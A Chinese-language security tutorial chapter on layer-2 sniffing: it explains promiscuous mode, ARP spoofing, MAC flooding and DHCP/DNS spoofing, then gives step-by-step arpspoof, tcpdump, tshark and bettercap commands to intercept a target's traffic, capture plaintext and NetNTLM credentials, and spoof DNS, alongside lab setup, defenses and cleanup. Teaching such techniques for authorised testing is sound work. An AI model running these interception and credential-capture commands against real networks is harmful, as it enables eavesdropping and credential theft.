嗅探：二层位置与凭证获取
========================================

本节导学
----------------------------------------
学完本节，你能判断一个网段是否具备嗅探条件，能用 ARP 重定向把双向流量引到自己的网卡并完成转发，能说清混杂模式、MAC 泛洪、DHCP 欺骗各自解决什么问题，并能识别"为什么在同交换机上却什么都抓不到"。前置是 tcp 与 udp 的封装、domain/basic 的解析流程。真实工作中这一页用于内网评估取证，也用于解释加密与分段为什么是最有效的对策。

能做什么
----------------------------------------
嗅探指在共享链路或可被诱导的链路上读取并非发给本机的流量。它成立需要两个条件同时满足：链路层能把帧送到你的网卡，且流量本身没有端到端加密。缺任何一个，嗅探都只能拿到噪声，而不是内容。

按"用什么手段让帧过来"分四类，每类一句判据：

- 混杂模式：网卡接收所有帧而不再按目的 MAC 过滤。在交换网络中单独开启它通常没有效果，因为交换机按 MAC 表定向转发；判据是抓包只看到广播与自己。
- ARP 欺骗：伪造 ARP 应答把网关或目标的 IP 映射到攻击者 MAC，双向流量改道后再转发，形成中间人。这是交换网络中最常用的手段，成功率取决于目标与网关是否会更新已有 ARP 缓存。
- MAC 泛洪：塞满交换机 CAM 表使其退化为广播转发，代价是明显异常与大量丢包，容易被发现。
- DHCP 与 DNS 欺骗：直接下发错误的网关或解析结果，效果比 ARP 更持久，也更难被终端用户察觉。

工具按"要不要串起动作"选：``arpspoof`` 与 dsniff 套件是最小可用组合，只做 ARP 重定向加协议解析；``bettercap`` 模块化，把 ARP、DHCP、DNS 欺骗与 HTTP/HTTPS 代理串在一起，交互式输出适合作战记录；``ettercap`` 图形与命令行双形态，插件生态老但完整；``mitmproxy`` 工作在应用层，配合以上任一手段做内容分析与改写。

环境准备
----------------------------------------
需要一个自己完全控制的二层网段：两台虚拟机加一台虚拟网关，或一台支持端口镜像的交换机。禁用 IPv6 与自动化的网络管理可以少一半干扰：

::

    sudo sysctl -w net.ipv4.ip_forward=1
    ip a show INTERFACE
    ip neigh

应看到：``ip_forward`` 返回 1（不转发会出现"抓到了但对方断网"）；``ip a`` 里你的地址与网关同网段；``ip neigh`` 里有网关的 MAC。

分步实操
----------------------------------------
第一步：先证明混杂模式无用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把预期打掉，才知道为什么要用 ARP 欺骗。

::

    sudo ip link set INTERFACE promisc on
    sudo tcpdump -i INTERFACE -nn -e 'not host TARGET_IP' -c 20

应看到：除广播、组播与你自己的流量外几乎没有别人的帧。判读要点：交换机只按 MAC 表转发，混杂模式在交换网里拿不到旁路流量——这是新手最常见的第一个错觉。

第二步：用 ARP 重定向做双向中间人
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把目标与网关互相指向你，使两个方向都经过你的网卡。

::

    # 终端 1：告诉目标"网关的 IP 在我的 MAC 上"
    sudo arpspoof -i INTERFACE -t TARGET_IP GATEWAY_IP

    # 终端 2：告诉网关"目标的 IP 在我的 MAC 上"
    sudo arpspoof -i INTERFACE -t GATEWAY_IP TARGET_IP

    # 终端 3：观察并落盘
    sudo tcpdump -i INTERFACE -nn -w CAP_FILE 'host TARGET_IP'

应看到：目标的 ``ip neigh`` 里网关 MAC 变成你的；``tcpdump`` 里同时出现目标的上行与下行；目标访问外网仍正常（因为内核转发了）。判读要点：只做单向会形成半双工中间人，表现为"能上网但很慢"或"下行抓不到"。

第三步：抓明文协议里的凭证
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：明文协议是最直接的战果，先确认哪些还在用。

::

    sudo tcpdump -i INTERFACE -nn -A 'tcp port 21 or tcp port 23 or tcp port 110'
    sudo tcpdump -i INTERFACE -nn -A 'tcp port 80 and (tcp[((tcp[12:1] & 0xf0) >> 2):4] = 0x47455420)'

应看到：FTP 的 ``USER``／``PASS``、Telnet 的整段交互、POP3 的 ``USER``／``PASS`` 都是明文；HTTP 里能看到 ``GET`` 行与 ``Authorization: Basic``。判读要点：Basic 认证只是 base64，解出即账号口令，它不构成保护。

第四步：抓 NTLM 响应用于离线或中继
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：SMB 与 HTTP NTLM 协商过程中会交换 NetNTLM 响应，先确认能抓到。

::

    sudo tcpdump -i INTERFACE -nn -w CAP_FILE 'tcp port 445'
    tshark -r CAP_FILE -Y 'ntlmssp.auth.username' -T fields -e ntlmssp.auth.username -e ntlmssp.ntlmserverchallenge

应看到：出现用户名与服务器挑战值；配合 challenge 与 response 可以离线比对候选口令，或把响应中继到另一台服务。判读要点：能抓到不代表能破解，NTLMv2 的强度取决于口令熵；中继的成功条件是对端未启用 SMB 签名。

第五步：串起多层欺骗并改写内容
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用 bettercap 把 ARP 与 DNS 一起做，验证"改完还能读"。

::

    sudo bettercap -iface INTERFACE
    # 交互式提示符里：
    # set arp.spoof.targets TARGET_IP
    # arp.spoof on
    # set dns.spoof.domains example.com
    # set dns.spoof.address TARGET_IP
    # dns.spoof on
    # net.sniff on

应看到：目标解析 ``example.com`` 得到你指定的地址，``net.sniff`` 实时打印明文请求。判读要点：DNS 欺骗比 ARP 更持久（改一次缓存能用很久），也更容易被终端用户忽略。

第六步：确认边界与恢复
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：验证什么情况下这套手法一定失败，并把环境还原。

::

    sudo arpspoof -i INTERFACE -t TARGET_IP GATEWAY_IP
    # 在目标上确认：同一交换机不同端口、端口隔离、VLAN 不同、WPA3 无线
    sudo pkill arpspoof
    sudo ip neigh flush all

应看到：跨 VLAN、开启端口隔离或私有 VLAN 的网络里，ARP 欺骗完全无效；无线侧未获得 PSK 时只能看到管理与广播帧。判读要点：嗅探的可靠性完全由网络结构决定，所以防御上加密与分段的效果远大于终端侧告警。

验证与判读
----------------------------------------
成功判据：你能在目标上看到网关 MAC 变化、在你的网卡上同时看到双向流量、并且目标业务不中断。失败时先查三件事：

1. 转发是否开启（``ip_forward``）。
2. 目标与网关是否有静态 ARP 绑定或已启用 DAI 保护。
3. 是否跨了 VLAN 或存在端口隔离。

可获取的凭证类型，按"难度从低到高"排列：明文协议（FTP、Telnet、HTTP Basic、明文 POP3/IMAP、SNMP v1/v2c）；NTLM（SMB 与 HTTP NTLM 协商过程中的 NetNTLM 响应，可离线爆破或中继）；Cookie 与 Token（未启用 HSTS 或走明文 HTTP 的会话 Cookie 可直接重放）；无认证服务暴露的查询（Redis、Memcached、Elasticsearch 的明文请求体本身就带数据）。

常见坑
----------------------------------------
- 只开混杂模式就等流量：交换网里不会有旁路帧。
- 不做双向欺骗：只看到一个方向，握手与响应永远对不上。
- 忘记开转发：目标直接断网，异常马上暴露。
- 以为抓到加密流量就有内容：TLS 1.3 之后被动侧只有元数据。
- 忽略恢复：ARP 缓存与 DNS 缓存会留在对端，环境还原要主动清。

练习
----------------------------------------
1. 在自建网段里对比混杂模式与 ARP 欺骗两种方式的抓包量。
2. 只做单向 ARP 欺骗，观察目标症状并解释原因。
3. 用 ``tcpdump -A`` 抓一次 HTTP Basic 认证，手工解出 base64 内容。
4. 在自己环境开启 SMB 签名后再试中继，说明为什么失败。
5. 组合题：某内网开启 DAI、DHCP Snooping 与端口隔离，给出三条你能确认的失败点，并说明改用哪种位置（网关、代理、终端）才可能继续。

小结
----------------------------------------
嗅探的两个前提是"帧能到你的网卡"和"内容没加密"。判据是网关 MAC 是否被改写、双向流量是否都在，动作是先确认网络结构再决定手段。

参考链接
----------------------------------------
- `bettercap <https://bettercap.org/>`_
- `RFC 826 An Ethernet Address Resolution Protocol <https://www.rfc-editor.org/rfc/rfc826>`_
- `Wireshark <https://www.wireshark.org/>`_
- `mitmproxy documentation <https://docs.mitmproxy.org/stable/>`_